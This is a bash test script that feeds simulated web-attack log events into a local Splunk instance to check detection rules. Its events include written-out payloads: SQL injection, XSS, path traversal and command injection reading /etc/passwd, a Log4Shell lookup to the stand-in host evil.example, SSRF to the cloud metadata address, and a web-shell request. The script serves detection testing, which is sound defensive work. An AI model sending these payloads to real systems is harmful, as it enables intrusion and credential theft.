#!/usr/bin/env bash
# Simulates web attack traffic into Splunk (index=web) via HEC to test the DAC detection rules.
# Uses only RFC 5737 documentation IPs (198.51.100.0/24). Token is read from the environment.
#   read -rs HEC_TOKEN; export HEC_TOKEN
#   bash tests/simulate_attacks.sh
set -u
: "${HEC_TOKEN:?HEC_TOKEN is not set}"
HEC_URL="${HEC_URL:-https://127.0.0.1:8088/services/collector/event}"

ev() {  # ev <src_ip> <uri> <status> <user_agent>
  curl -sk "$HEC_URL" -H "Authorization: Splunk $HEC_TOKEN" \
    -d "{\"index\":\"web\",\"sourcetype\":\"nginx:access\",\"event\":{\"src_ip\":\"$1\",\"uri\":\"$2\",\"status\":$3,\"user_agent\":\"$4\"}}" >/dev/null
}
UA='Mozilla/5.0'

echo "[1] SQL Injection";            ev 198.51.100.9  "/products?id=1' UNION SELECT username,password FROM users--" 200 "sqlmap/1.7"
echo "[2] XSS";                      ev 198.51.100.10 '/search?q=<script>alert(1)</script>' 200 "$UA"
echo "[3] Path Traversal";           ev 198.51.100.11 '/view?page=..%2f..%2fetc%2fpasswd' 403 "$UA"
echo "[4] Command Injection";        ev 198.51.100.12 '/ping?host=1.1.1.1;cat /etc/passwd' 200 'curl/8.0'
echo "[5] Brute Force";              for i in 1 2 3 4 5 6; do ev 198.51.100.13 '/api/login' 401 "$UA"; done
echo "[6] Brute Force -> Success";   for i in 1 2 3 4 5 6; do ev 198.51.100.14 '/api/login' 401 "$UA"; done; sleep 2; ev 198.51.100.14 '/api/login' 200 "$UA"
echo "[7] Sensitive files";          ev 198.51.100.15 '/.env' 200 "$UA"; ev 198.51.100.15 '/.git/config' 404 "$UA"; ev 198.51.100.15 '/backup.sql' 403 "$UA"
echo "[8] Scanner tool";             ev 198.51.100.16 '/' 200 'Nikto/2.5.0'
echo "[9] Authz failure spike";      for p in /admin/users /admin/config /internal/api /secret /private /manage; do ev 198.51.100.17 "$p" 403 "$UA"; done
echo "[10] Repeated 5xx";            for i in 1 2 3; do ev 198.51.100.18 "/api/report?id=$i" 500 "$UA"; done
echo "[11] High request rate";       for i in $(seq 1 40); do ev 198.51.100.19 "/index.php?page=$i" 200 "$UA"; done
echo "[12] Log4Shell";               ev 198.51.100.20 '/?x=${jndi:ldap://evil.example/a}' 200 "$UA"
echo "[13] SSRF";                    ev 198.51.100.21 '/fetch?url=http://169.254.169.254/latest/meta-data/' 200 "$UA"
echo "[14] Web shell";               ev 198.51.100.22 '/uploads/shell.php?cmd=id' 200 "$UA"
echo "[15] 404 enumeration";         for i in $(seq 1 20); do ev 198.51.100.23 "/dir$i/" 404 'gobuster/3.6'; done
echo "Done. Wait for the next scheduled run (<=5 min) or open each DAC alert and click Run."
